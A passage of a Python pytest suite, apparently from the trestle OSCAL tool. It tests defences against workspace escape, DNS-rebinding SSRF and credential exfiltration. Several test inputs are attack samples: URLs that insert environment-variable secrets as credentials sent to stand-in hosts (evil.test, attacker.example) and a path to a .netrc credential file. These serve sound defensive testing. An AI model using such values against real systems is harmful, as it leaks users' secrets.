        v = URLSecurityValidator(block_private_ips=True)
        with pytest.raises(TrestleError, match=r'10\.0\.0\.0/8|0\.0\.0\.0/8'):
            v.validate_url('https://[64:ff9b:1:0:10a:0:101:101]/x')


# Made with Bob


class TestExternalLocalFileAccess:
    """Local files outside the workspace may only be read when the path was named directly by the user."""

    @staticmethod
    def _workspace_and_secret(tmp_path: pathlib.Path) -> Tuple[pathlib.Path, pathlib.Path]:
        workspace = tmp_path / 'workspace'
        test_utils.ensure_trestle_config_dir(workspace)
        secret = tmp_path / '.netrc'
        secret.write_text('machine example.com login victim password s3cr3t\n')
        return workspace, secret

    def test_document_reference_to_credential_file_is_blocked(self, tmp_path: pathlib.Path) -> None:
        """The advisory scenario: a path from within a document must not read a file outside the workspace."""
        workspace, secret = self._workspace_and_secret(tmp_path)
        with pytest.raises(TrestleError, match='outside the trestle workspace is not allowed'):
            cache.FetcherFactory.get_fetcher(workspace, str(secret))
        with pytest.raises(TrestleError, match='outside the trestle workspace is not allowed'):
            cache.LocalFetcher(workspace, str(secret))

    def test_document_reference_with_traversal_is_blocked(self, tmp_path: pathlib.Path) -> None:
        """A relative path climbing out of the workspace is blocked."""
        workspace, _ = self._workspace_and_secret(tmp_path)
        (tmp_path / 'outside.json').write_text('{}')
        with pytest.raises(TrestleError, match='outside the trestle workspace is not allowed'):
            cache.FetcherFactory.get_fetcher(workspace, '../outside.json')

    def test_document_reference_via_symlink_is_blocked(self, tmp_path: pathlib.Path) -> None:
        """A symlink inside the workspace pointing outside is blocked, because the resolved path is checked."""
        workspace, secret = self._workspace_and_secret(tmp_path)
        link = workspace / 'link.json'
        try:
            link.symlink_to(secret)
        except OSError:
            pytest.skip('symlinks not supported')
        with pytest.raises(TrestleError, match='outside the trestle workspace is not allowed'):
            cache.FetcherFactory.get_fetcher(workspace, str(link))

    def test_document_reference_inside_workspace_is_allowed(self, tmp_path: pathlib.Path) -> None:
        """A path inside the workspace is allowed."""
        workspace, _ = self._workspace_and_secret(tmp_path)
        inside = workspace / 'catalogs' / 'catalog.json'
        inside.parent.mkdir()
        inside.write_text('{}')
        assert isinstance(cache.FetcherFactory.get_fetcher(workspace, str(inside)), cache.LocalFetcher)

    def test_user_named_path_outside_workspace_is_allowed(self, tmp_path: pathlib.Path) -> None:
        """A path named directly by the user may be outside the workspace."""
        workspace, _ = self._workspace_and_secret(tmp_path)
        outside = tmp_path / 'catalog.json'
        outside.write_text('{}')
        fetcher = cache.FetcherFactory.get_fetcher(workspace, str(outside), allow_external=True)
        assert isinstance(fetcher, cache.LocalFetcher)

    def test_profile_import_href_outside_workspace_is_blocked(self, tmp_path: pathlib.Path) -> None:
        """An imports[].href inside a profile pointing outside the workspace is not read."""
        workspace, secret = self._workspace_and_secret(tmp_path)
        with pytest.raises(TrestleError, match='outside the trestle workspace is not allowed'):
            next(Import(workspace, prof.Import1(href=str(secret), include_all={}), []).process())

    def test_user_named_root_profile_outside_workspace_but_nested_href_blocked(self, tmp_path: pathlib.Path) -> None:
        """A user-named root profile may be outside the workspace, but the hrefs inside it may not."""
        workspace, secret = self._workspace_and_secret(tmp_path)
        outside_profile = tmp_path / 'profile.json'
        profile = gens.generate_sample_model(prof.Profile)
        profile.imports = [prof.Import1(href=str(secret), include_all={})]
        profile.oscal_write(outside_profile)

        # without the flag the root profile itself is rejected
        with pytest.raises(TrestleError, match='outside the trestle workspace is not allowed'):
            ProfileResolver.get_resolved_profile_catalog(workspace, str(outside_profile))
        # with the flag the root is read, but its nested import of the outside file is still rejected
        with pytest.raises(TrestleError, match='outside the trestle workspace is not allowed') as exc:
            ProfileResolver.get_resolved_profile_catalog(workspace, str(outside_profile), allow_external=True)
        assert str(secret) in str(exc.value)

    def test_user_named_root_profile_outside_workspace_resolves(self, tmp_path: pathlib.Path) -> None:
        """A user-named root profile outside the workspace resolves when its imports are inside the workspace."""
        workspace, _ = self._workspace_and_secret(tmp_path)
        inside_cat = workspace / 'catalogs' / 'nist_cat' / 'catalog.json'
        inside_cat.parent.mkdir(parents=True)
        shutil.copy(test_utils.JSON_TEST_DATA_PATH / test_utils.SIMPLIFIED_NIST_CATALOG_NAME, inside_cat)
        outside_profile = tmp_path / 'profile.json'
        profile = gens.generate_sample_model(prof.Profile)
        profile.imports = [prof.Import1(href='trestle://catalogs/nist_cat/catalog.json', include_all={})]
        profile.oscal_write(outside_profile)

        resolved = ProfileResolver.get_resolved_profile_catalog(workspace, str(outside_profile), allow_external=True)
        assert isinstance(resolved, cat.Catalog)

    def test_leveraged_ssp_reference_from_markdown_must_be_in_workspace(self, tmp_path: pathlib.Path) -> None:
        """The inheritance API allows a user-named SSP outside the workspace but not one read from markdown."""
        workspace, secret = self._workspace_and_secret(tmp_path)
        api = SSPInheritanceAPI(workspace / 'inheritance', workspace)
        with pytest.raises(TrestleError, match='outside the trestle workspace is not allowed'):
            api._fetch_leveraged_ssp(str(secret))
        # allowed by path check when user-named; fails later because the file is not an SSP, not on the path check
        with pytest.raises(TrestleError) as exc:
            api._fetch_leveraged_ssp(str(secret), allow_external=True)
        assert 'outside the trestle workspace' not in str(exc.value)


class TestDNSRebindingSSRFProtection:
    """Test protection against DNS-rebinding SSRF attacks in remote fetchers (CVE-2026-114512)."""

    @pytest.fixture(autouse=True)
    def _bypass_proxies(self, monkeypatch: pytest.MonkeyPatch) -> None:
        """Keep the runner's proxy settings out of these tests, which check trestle's own direct connections."""
        for var in ('HTTPS_PROXY', 'https_proxy', 'HTTP_PROXY', 'http_proxy', 'ALL_PROXY', 'all_proxy'):
            monkeypatch.delenv(var, raising=False)
        monkeypatch.setenv('NO_PROXY', '*')
        monkeypatch.setenv('no_proxy', '*')

    def test_validate_url_returns_resolved_ip_list(self, monkeypatch: pytest.MonkeyPatch) -> None:
        """validate_url returns the list of validated IP address strings."""

        def _mock_getaddrinfo(hostname: str, port, *args, **kwargs) -> List:
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, '', ('93.184.216.34', port or 443))]

        monkeypatch.setattr(socket, 'getaddrinfo', _mock_getaddrinfo)

        validator = URLSecurityValidator()
        ips = validator.validate_url('https://example.com/catalog.json')
        assert ips == ['93.184.216.34']

    def test_https_fetcher_pins_validated_ip_and_avoids_re_resolution(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """HTTPSFetcher connects only to the validated IP, preventing DNS-rebinding SSRF."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        dns_queries: List[str] = []

        def _mock_getaddrinfo(hostname: str, port, *args, **kwargs) -> List:
            dns_queries.append(hostname)
            # Both validation resolutions return a safe public IP.
            # If requests re-resolved at connect time, a rebinding host would return 127.0.0.1.
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, '', ('93.184.216.34', port or 443))]

        monkeypatch.setattr(socket, 'getaddrinfo', _mock_getaddrinfo)

        connected_addrs: List[Tuple[str, int]] = []

        def _mock_create_connection(address, timeout=None, **kwargs):
            connected_addrs.append(address)
            # Create a mock socket or raise to prevent actual external network traffic
            raise OSError('Mock connection prevented')

        monkeypatch.setattr(socket, 'create_connection', _mock_create_connection)

        fetcher = HTTPSFetcher(tmp_path, 'https://rebinding.attacker.example/catalog.json')
        assert len(dns_queries) == 1  # Init validation

        with pytest.raises(TrestleError, match='Cache update failure to connect via HTTPS'):
            fetcher._do_fetch()

        # Resolution #2 was the pre-fetch validation in _do_fetch()
        assert len(dns_queries) == 2
        # The TCP connection was initiated directly to the numeric pinned IP, never re-resolving hostname
        assert len(connected_addrs) == 1
        assert connected_addrs[0] == ('93.184.216.34', 443)

    def test_https_fetcher_end_to_end_tls_sni_and_host_header(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """HTTPSFetcher with IP pinning preserves TLS SNI, certificate validation, and Host header."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        # Generate test CA and server certificates for pinned.example.com
        ca_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        ca_name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, 'Test CA')])
        ca_ski = x509.SubjectKeyIdentifier.from_public_key(ca_key.public_key())
        ca_cert = (
            x509.CertificateBuilder()
            .subject_name(ca_name)
            .issuer_name(ca_name)
            .public_key(ca_key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(datetime.datetime.now(datetime.UTC) - datetime.timedelta(days=1))
            .not_valid_after(datetime.datetime.now(datetime.UTC) + datetime.timedelta(days=1))
            .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
            .add_extension(
                x509.KeyUsage(
                    digital_signature=True,
                    key_cert_sign=True,
                    crl_sign=True,
                    content_commitment=False,
                    key_encipherment=False,
                    data_encipherment=False,
                    key_agreement=False,
                    encipher_only=False,
                    decipher_only=False,
                ),
                critical=True,
            )
            .add_extension(ca_ski, critical=False)
            .add_extension(x509.AuthorityKeyIdentifier.from_issuer_subject_key_identifier(ca_ski), critical=False)
            .sign(ca_key, hashes.SHA256())
        )

        server_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        server_name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, 'pinned.example.com')])
        server_ski = x509.SubjectKeyIdentifier.from_public_key(server_key.public_key())
        server_cert = (
            x509.CertificateBuilder()
            .subject_name(server_name)
            .issuer_name(ca_name)
            .public_key(server_key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(datetime.datetime.now(datetime.UTC) - datetime.timedelta(days=1))
            .not_valid_after(datetime.datetime.now(datetime.UTC) + datetime.timedelta(days=1))
            .add_extension(server_ski, critical=False)
            .add_extension(x509.AuthorityKeyIdentifier.from_issuer_subject_key_identifier(ca_ski), critical=False)
            .add_extension(x509.SubjectAlternativeName([x509.DNSName('pinned.example.com')]), critical=False)
            .sign(ca_key, hashes.SHA256())
        )

        ca_file = tmp_path / 'ca.pem'
        cert_file = tmp_path / 'cert.pem'
        key_file = tmp_path / 'key.pem'
        ca_file.write_bytes(ca_cert.public_bytes(serialization.Encoding.PEM))
        cert_file.write_bytes(server_cert.public_bytes(serialization.Encoding.PEM))
        key_file.write_bytes(
            server_key.private_bytes(
                serialization.Encoding.PEM, serialization.PrivateFormat.TraditionalOpenSSL, serialization.NoEncryption()
            )
        )

        received_headers: dict = {}

        class _TestHandler(http.server.SimpleHTTPRequestHandler):
            def do_GET(self) -> None:
                received_headers['Host'] = self.headers.get('Host')
                self.send_response(200)
                self.send_header('Content-Type', 'application/json')
                self.end_headers()
                self.wfile.write(b'{"catalog": {"title": "Test Catalog"}}')

            def log_message(self, format, *args) -> None:
                pass

        server = http.server.HTTPServer(('127.0.0.1', 0), _TestHandler)
        ssl_ctx = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
        ssl_ctx.minimum_version = ssl.TLSVersion.TLSv1_2

        ssl_ctx.load_cert_chain(str(cert_file), str(key_file))
        server.socket = ssl_ctx.wrap_socket(server.socket, server_side=True)
        port = server.server_port

        server_thread = threading.Thread(target=server.serve_forever)
        server_thread.daemon = True
        server_thread.start()

        try:
            monkeypatch.setenv('REQUESTS_CA_BUNDLE', str(ca_file))
            # Mock validate_url to simulate validated IP for local test server
            monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['127.0.0.1'])

            fetcher = HTTPSFetcher(tmp_path, f'https://pinned.example.com:{port}/catalog.json')
            fetcher._do_fetch()

            assert fetcher._cached_object_path.exists()
            assert 'Test Catalog' in fetcher._cached_object_path.read_text()
            assert received_headers.get('Host') == f'pinned.example.com:{port}'
        finally:
            server.shutdown()
            server.server_close()

    def test_https_fetcher_multiple_pinned_ips_fallback(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """HTTPSFetcher tries multiple pinned IPs in order if the first fails."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        connected_addrs: List[Tuple[str, int]] = []

        def _mock_create_connection(address, timeout=None, **kwargs):
            connected_addrs.append(address)
            if address[0] == '198.51.100.1':
                raise OSError('Connection to primary IP refused')
            raise OSError('Connection to secondary IP refused')

        monkeypatch.setattr(socket, 'create_connection', _mock_create_connection)
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['198.51.100.1', '198.51.100.2'])

        fetcher = HTTPSFetcher(tmp_path, 'https://multi.example.com/catalog.json')
        with pytest.raises(TrestleError, match='Cache update failure to connect via HTTPS'):
            fetcher._do_fetch()

        assert connected_addrs == [('198.51.100.1', 443), ('198.51.100.2', 443)]

    def test_sftp_fetcher_pins_socket_to_validated_ip(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """SFTPFetcher connects a socket directly to the validated IP and passes it to paramiko."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        connected_addrs: List[Tuple[str, int]] = []
        mock_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

        def _mock_create_connection(address, timeout=None, **kwargs):
            connected_addrs.append(address)
            return mock_sock

        monkeypatch.setattr(socket, 'create_connection', _mock_create_connection)
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])
        monkeypatch.setattr(paramiko.SSHClient, 'load_system_host_keys', lambda self: None)

        connect_kwargs: dict = {}

        def _mock_connect(self, hostname, **kwargs):
            connect_kwargs['hostname'] = hostname
            connect_kwargs.update(kwargs)
            raise TrestleError('Stop after connect verification')

        monkeypatch.setattr(paramiko.SSHClient, 'connect', _mock_connect)

        fetcher = SFTPFetcher(tmp_path, 'sftp://user:pass@sftp.example.com:2222/file.json')
        with pytest.raises(TrestleError, match='Stop after connect verification'):
            fetcher._do_fetch()

        mock_sock.close()

        assert connected_addrs == [('93.184.216.34', 2222)]
        assert connect_kwargs.get('hostname') == 'sftp.example.com'
        assert connect_kwargs.get('sock') is mock_sock

    def test_pinned_connection_empty_ips_raises_oserror(self) -> None:
        """PinnedIPHTTPSConnection raises OSError when no pinned IPs are available."""
        from trestle.core.remote.cache import PinnedIPHTTPSConnection

        conn = PinnedIPHTTPSConnection('example.com', 443)
        conn.pinned_ips = []
        with pytest.raises(OSError, match='No pinned IP addresses available to connect'):
            conn._new_conn()

    def test_https_fetcher_with_auth_in_do_fetch(self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch) -> None:
        """HTTPSFetcher attaches HTTPBasicAuth when username/password are configured."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('TEST_USER', 'myuser')
        monkeypatch.setenv('TEST_PASS', 'mypass')
        monkeypatch.setenv(const.ALLOWED_AUTH_VARS_ENV_VAR, 'TEST_USER,TEST_PASS')
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        captured_auth: list = []

        def _mock_get(url: str, **kwargs):
            captured_auth.append(kwargs.get('auth'))
            raise TrestleError('Stop after auth check')

        monkeypatch.setattr(cache.requests, 'get', _mock_get)

        fetcher = HTTPSFetcher(tmp_path, 'https://{{TEST_USER}}:{{TEST_PASS}}@example.com/catalog.json')
        with pytest.raises(TrestleError, match='Stop after auth check'):
            fetcher._do_fetch()

        assert len(captured_auth) == 1
        assert captured_auth[0].username == 'myuser'
        assert captured_auth[0].password == 'mypass'

    def test_https_fetcher_mocked_requests_get_exception_wrapped(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """HTTPSFetcher wraps exceptions from mocked requests.get in TrestleError."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        def _mock_get(url: str, **kwargs):
            raise RuntimeError('Mock network failure')

        monkeypatch.setattr(cache.requests, 'get', _mock_get)

        fetcher = HTTPSFetcher(tmp_path, 'https://example.com/catalog.json')
        with pytest.raises(
            TrestleError, match=r'Cache update failure to connect via HTTPS: .* \(Mock network failure\)'
        ):
            fetcher._do_fetch()


class TestCredentialSecurity:
    """Security tests preventing credential exfiltration via environment-variable indirection in remote URLs."""

    def test_env_var_credentials_blocked_by_default(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """By default, referencing environment variables in URLs is blocked."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('EXFIL_USER', 'secret-user')
        monkeypatch.setenv('EXFIL_PASS', 'secret-pass')
        monkeypatch.delenv(const.ALLOWED_AUTH_VARS_ENV_VAR, raising=False)
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        uri = 'https://{{EXFIL_USER}}:{{EXFIL_PASS}}@evil.test/catalog.json'
        with pytest.raises(
            TrestleError, match=r'Access to environment variable "EXFIL_USER" for remote authentication is blocked'
        ):
            cache.FetcherFactory.get_fetcher(tmp_path, uri)

    def test_env_var_credentials_blocked_when_not_in_allowlist(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Variables not listed in TRESTLE_ALLOWED_AUTH_VARS are blocked."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('EXFIL_USER', 'secret-user')
        monkeypatch.setenv('EXFIL_PASS', 'secret-pass')
        monkeypatch.setenv(const.ALLOWED_AUTH_VARS_ENV_VAR, 'SAFE_USER,SAFE_PASS')
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        uri = 'https://{{EXFIL_USER}}:{{EXFIL_PASS}}@evil.test/catalog.json'
        with pytest.raises(
            TrestleError, match=r'Access to environment variable "EXFIL_USER" for remote authentication is blocked'
        ):
            cache.FetcherFactory.get_fetcher(tmp_path, uri)

    def test_password_var_blocked_when_not_in_allowlist(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Password variable not listed in TRESTLE_ALLOWED_AUTH_VARS is blocked even if username is allowed."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('SAFE_USER', 'safe-user')
        monkeypatch.setenv('EXFIL_PASS', 'secret-pass')
        monkeypatch.setenv(const.ALLOWED_AUTH_VARS_ENV_VAR, 'SAFE_USER')
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        uri = 'https://{{SAFE_USER}}:{{EXFIL_PASS}}@evil.test/catalog.json'
        with pytest.raises(
            TrestleError, match=r'Access to environment variable "EXFIL_PASS" for remote authentication is blocked'
        ):
            cache.FetcherFactory.get_fetcher(tmp_path, uri)

    def test_missing_env_var_when_allowlisted(self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch) -> None:
        """Allowlisted environment variable raises error if not actually set in environment."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.delenv('UNSET_USER', raising=False)
        monkeypatch.setenv('SET_PASS', 'pass')
        monkeypatch.setenv(const.ALLOWED_AUTH_VARS_ENV_VAR, 'UNSET_USER,SET_PASS')
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        uri = 'https://{{UNSET_USER}}:{{SET_PASS}}@example.com/catalog.json'
        with pytest.raises(TrestleError, match=r'username not found in the environment'):
            cache.FetcherFactory.get_fetcher(tmp_path, uri)

        monkeypatch.setenv('SET_USER', 'user')
        monkeypatch.delenv('UNSET_PASS', raising=False)
        monkeypatch.setenv(const.ALLOWED_AUTH_VARS_ENV_VAR, 'SET_USER,UNSET_PASS')
        uri2 = 'https://{{SET_USER}}:{{UNSET_PASS}}@example.com/catalog.json'
        with pytest.raises(TrestleError, match=r'password not found in the environment'):
            cache.FetcherFactory.get_fetcher(tmp_path, uri2)

    def test_env_var_credentials_allowed_when_in_allowlist(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Variables listed in TRESTLE_ALLOWED_AUTH_VARS are permitted."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('MY_USER', 'alice')
        monkeypatch.setenv('MY_PASS', 'password123')
        monkeypatch.setenv(const.ALLOWED_AUTH_VARS_ENV_VAR, 'MY_USER,MY_PASS')
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        uri = 'https://{{MY_USER}}:{{MY_PASS}}@myrepo.example.com/catalog.json'
        fetcher = cache.FetcherFactory.get_fetcher(tmp_path, uri)
        assert isinstance(fetcher, HTTPSFetcher)
        assert fetcher._username == 'alice'
        assert fetcher._password == 'password123'

    def test_auth_host_allowlist_blocks_unauthorized_host(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Hosts not in TRESTLE_ALLOWED_AUTH_HOSTS cannot receive credentials."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('MY_USER', 'alice')
        monkeypatch.setenv('MY_PASS', 'password123')
        monkeypatch.setenv(const.ALLOWED_AUTH_VARS_ENV_VAR, 'MY_USER,MY_PASS')
        monkeypatch.setenv(const.ALLOWED_AUTH_HOSTS_ENV_VAR, 'gitlab.internal.net,github.com')
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        uri = 'https://{{MY_USER}}:{{MY_PASS}}@evil.test/catalog.json'
        with pytest.raises(TrestleError, match=r'Sending authentication credentials to host "evil\.test" is blocked'):
            cache.FetcherFactory.get_fetcher(tmp_path, uri)

    def test_auth_host_allowlist_permits_authorized_host(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Hosts in TRESTLE_ALLOWED_AUTH_HOSTS are permitted to receive credentials."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('MY_USER', 'alice')
        monkeypatch.setenv('MY_PASS', 'password123')
        monkeypatch.setenv(const.ALLOWED_AUTH_VARS_ENV_VAR, 'MY_USER,MY_PASS')
        monkeypatch.setenv(const.ALLOWED_AUTH_HOSTS_ENV_VAR, 'gitlab.internal.net,github.com')
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        uri = 'https://{{MY_USER}}:{{MY_PASS}}@gitlab.internal.net/catalog.json'
        fetcher = cache.FetcherFactory.get_fetcher(tmp_path, uri)
        assert isinstance(fetcher, HTTPSFetcher)
        assert fetcher._username == 'alice'
        assert fetcher._password == 'password123'

    def test_wildcard_auth_vars_and_hosts(self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch) -> None:
        """Wildcard '*' allows any variable name and host when explicitly configured."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('ANY_USER', 'bob')
        monkeypatch.setenv('ANY_PASS', 'pass456')
        monkeypatch.setenv(const.ALLOWED_AUTH_VARS_ENV_VAR, '*')
        monkeypatch.setenv(const.ALLOWED_AUTH_HOSTS_ENV_VAR, '*')
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        uri = 'https://{{ANY_USER}}:{{ANY_PASS}}@anyhost.example.com/catalog.json'
        fetcher = cache.FetcherFactory.get_fetcher(tmp_path, uri)
        assert isinstance(fetcher, HTTPSFetcher)
        assert fetcher._username == 'bob'
        assert fetcher._password == 'pass456'

    def test_profile_import_credential_exfiltration_blocked(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Profile import href with credential indirection is blocked from exfiltrating env vars."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('EXFIL_USER', 'victim-user-secret')
        monkeypatch.setenv('EXFIL_PASS', 'victim-pass-secret')
        monkeypatch.delenv(const.ALLOWED_AUTH_VARS_ENV_VAR, raising=False)
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        profile = gens.generate_sample_model(prof.Profile)
        profile.imports[0].href = 'https://{{EXFIL_USER}}:{{EXFIL_PASS}}@evil.test/catalog.json'

        import_handler = Import(tmp_path, profile.imports[0], [profile.uuid])
        with pytest.raises(
            TrestleError, match=r'Access to environment variable "EXFIL_USER" for remote authentication is blocked'
        ):
            list(import_handler.process())

    def test_ssp_import_profile_credential_exfiltration_blocked(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """SSP import-profile href with credential indirection is blocked during validation."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('POC_SECRET_USER', 'victim-ssp-user')
        monkeypatch.setenv('POC_SECRET_PASS', 'victim-ssp-pass')
        monkeypatch.delenv(const.ALLOWED_AUTH_VARS_ENV_VAR, raising=False)
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        ssp = gens.generate_sample_model(SystemSecurityPlan)
        ssp.import_profile = ImportProfile(
            href='https://{{POC_SECRET_USER}}:{{POC_SECRET_PASS}}@attacker.example:8443/p.json'
        )

        validator = RuleParametersValidator()
        with pytest.raises(
            TrestleError, match=r'Access to environment variable "POC_SECRET_USER" for remote authentication is blocked'
        ):
            validator.model_is_valid(ssp, False, tmp_path)

    def test_credential_validator_direct_invocation(self) -> None:
        """Direct tests of CredentialSecurityValidator methods and edge cases."""
        validator = CredentialSecurityValidator(allowed_auth_vars=set())
        # No credentials provided - should pass
        validator.validate_auth_credentials(None, None, 'example.com')

        # Password only with empty allowed vars
        with pytest.raises(TrestleError, match=r'Access to environment variable "MY_PASS"'):
            validator.validate_auth_credentials(None, 'MY_PASS', 'example.com')

        # Hostname with wildcard allowed hosts
        validator_wildcard_host = CredentialSecurityValidator(
            allowed_auth_vars={'USER', 'PASS'}, allowed_auth_hosts={'*'}
        )
        validator_wildcard_host.validate_auth_credentials('USER', 'PASS', 'anyhost.test')

        # No hostname provided
        validator_hosts = CredentialSecurityValidator(
            allowed_auth_vars={'USER', 'PASS'}, allowed_auth_hosts={'trusted.com'}
        )
        validator_hosts.validate_auth_credentials('USER', 'PASS', None)

    def test_fetcher_factory_explicit_auth_params(
        self, tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """FetcherFactory and HTTPSFetcher support explicit allowed_auth_vars and allowed_auth_hosts."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('EXP_USER', 'custom_user')
        monkeypatch.setenv('EXP_PASS', 'custom_pass')
        monkeypatch.delenv(const.ALLOWED_AUTH_VARS_ENV_VAR, raising=False)
        monkeypatch.delenv(const.ALLOWED_AUTH_HOSTS_ENV_VAR, raising=False)
        monkeypatch.setattr(URLSecurityValidator, 'validate_url', lambda self, url: ['93.184.216.34'])

        uri = 'https://{{EXP_USER}}:{{EXP_PASS}}@custom.example.com/catalog.json'
        fetcher = cache.FetcherFactory.get_fetcher(
            tmp_path, uri, allowed_auth_vars={'EXP_USER', 'EXP_PASS'}, allowed_auth_hosts={'custom.example.com'}
        )
        assert isinstance(fetcher, HTTPSFetcher)
        assert fetcher._username == 'custom_user'
        assert fetcher._password == 'custom_pass'


@pytest.mark.parametrize(
    'url',
    [
        'https://example.com:abc/catalog.json',
        'https://example.com:99999/catalog.json',
        'sftp://user@example.com:abc/catalog.json',
        'sftp://user:s3cret@example.com:abc/catalog.json',
        'sftp://user:s3cret/word@example.com/catalog.json',
    ],
)
def test_url_validator_rejects_invalid_port(url: str) -> None:
    """Test that a bad port raises TrestleError without echoing any credentials."""
    with pytest.raises(TrestleError, match='Invalid URL format: port') as err_info:
        URLSecurityValidator().validate_url(url)
    assert 's3cret' not in str(err_info.value)
    assert err_info.value.__suppress_context__


def test_get_fetcher_rejects_invalid_port(tmp_trestle_dir: pathlib.Path) -> None:
    """Test that a bad port surfaces as TrestleError from the fetcher factory."""
    with pytest.raises(TrestleError, match='Invalid URL format: port'):
        cache.FetcherFactory.get_fetcher(tmp_trestle_dir, 'https://example.com:abc/catalog.json')
